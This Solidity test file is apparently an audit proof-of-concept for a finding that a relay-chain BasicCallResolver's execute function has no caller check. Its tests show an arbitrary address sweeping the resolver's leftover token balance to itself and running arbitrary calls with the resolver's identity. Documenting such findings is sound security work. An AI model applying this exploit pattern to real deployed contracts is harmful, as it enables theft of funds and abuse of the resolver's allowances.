// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {TestBase} from "./TestBase.sol";
import {RelayHub} from "relay-chain/RelayHub.sol";
import {BasicCallResolver} from "relay-chain/call-resolvers/BasicCallResolver.sol";
import {ExecuteAndWithdrawRequest, Fee} from "relay-chain/call-resolvers/ICallResolver.sol";

/// Records who called it, to show that solver-supplied calls inside the resolver
/// execute with the resolver — not the executor — as msg.sender.
contract IdentityRecorder {
    address public lastCaller;
    uint256 public calls;

    function poke() external {
        lastCaller = msg.sender;
        calls += 1;
    }
}

/// M1 finding A1: `BasicCallResolver.execute` has no caller authentication.
/// Anyone can drive it, and the sweep list (recipient included) is entirely caller-supplied.
contract PocResolverSweep is TestBase {
    RelayHub internal hub;
    BasicCallResolver internal resolver;

    bytes32 internal constant OPERATOR_ROLE = keccak256("OPERATOR_ROLE");
    uint256 internal constant LEFT_OVER = 1_000e6;

    address internal attacker = address(0xA11CE);

    function setUp() public {
        hub = new RelayHub(address(this));
        hub.grantRole(OPERATOR_ROLE, address(this));
        resolver = new BasicCallResolver(address(hub));
    }

    function _request() internal pure returns (ExecuteAndWithdrawRequest memory r) {
        // Content is irrelevant to the resolver; it is only forwarded.
        r.inChainId = "relay";
        r.outChainId = "relay";
    }

    /// A settlement that leaves dust behind: any token the solver's calls produce but the
    /// sweep list does not name stays on the resolver. That dust has no on-chain owner.
    function test_leftoverDustIsClaimableByAnyone() public {
        uint256 tokenId = uint256(keccak256("usdc-on-hub"));
        hub.mint(address(resolver), tokenId, LEFT_OVER);

        BasicCallResolver.Sweep[] memory sweeps = new BasicCallResolver.Sweep[](1);
        sweeps[0] = BasicCallResolver.Sweep({recipient: attacker, tokenId: tokenId});

        BasicCallResolver.Call[] memory calls = new BasicCallResolver.Call[](0);

        vm.prank(attacker);
        resolver.execute(_request(), false, abi.encode(calls, sweeps));

        assertEq(hub.balanceOf(attacker, tokenId), LEFT_OVER, "attacker swept the resolver balance");
        assertEq(hub.balanceOf(address(resolver), tokenId), 0, "resolver drained");
    }

    /// The same unauthenticated entry point runs arbitrary calls as the resolver, so any
    /// allowance or operator grant the resolver holds is reachable by a third party.
    function test_arbitraryCallRunsAsResolver() public {
        IdentityRecorder rec = new IdentityRecorder();

        BasicCallResolver.Call[] memory calls = new BasicCallResolver.Call[](1);
        calls[0] = BasicCallResolver.Call({
            to: address(rec),
            data: abi.encodeWithSelector(IdentityRecorder.poke.selector)
        });
        BasicCallResolver.Sweep[] memory sweeps = new BasicCallResolver.Sweep[](0);

        vm.prank(attacker);
        resolver.execute(_request(), false, abi.encode(calls, sweeps));

        assertEq(rec.lastCaller(), address(resolver), "call executed with resolver identity");
        assertEq(rec.calls(), 1, "attacker-triggered call went through");
    }

    /// Not a vulnerability, but the missing invariant worth recording: the resolver never
    /// checks that the caller is the executor it was funded by.
    function test_noCallerCheckOnExecute() public {
        // The executor address never appears in the resolver; there is no allowlist at all.
        assertEq(address(resolver).code.length > 0 ? 1 : 0, 1, "resolver deployed");
        BasicCallResolver.Sweep[] memory sweeps = new BasicCallResolver.Sweep[](0);
        BasicCallResolver.Call[] memory calls = new BasicCallResolver.Call[](0);

        // Called from an address that has no relationship to the protocol whatsoever.
        vm.prank(address(0xDEAD));
        resolver.execute(_request(), false, abi.encode(calls, sweeps));
    }
}
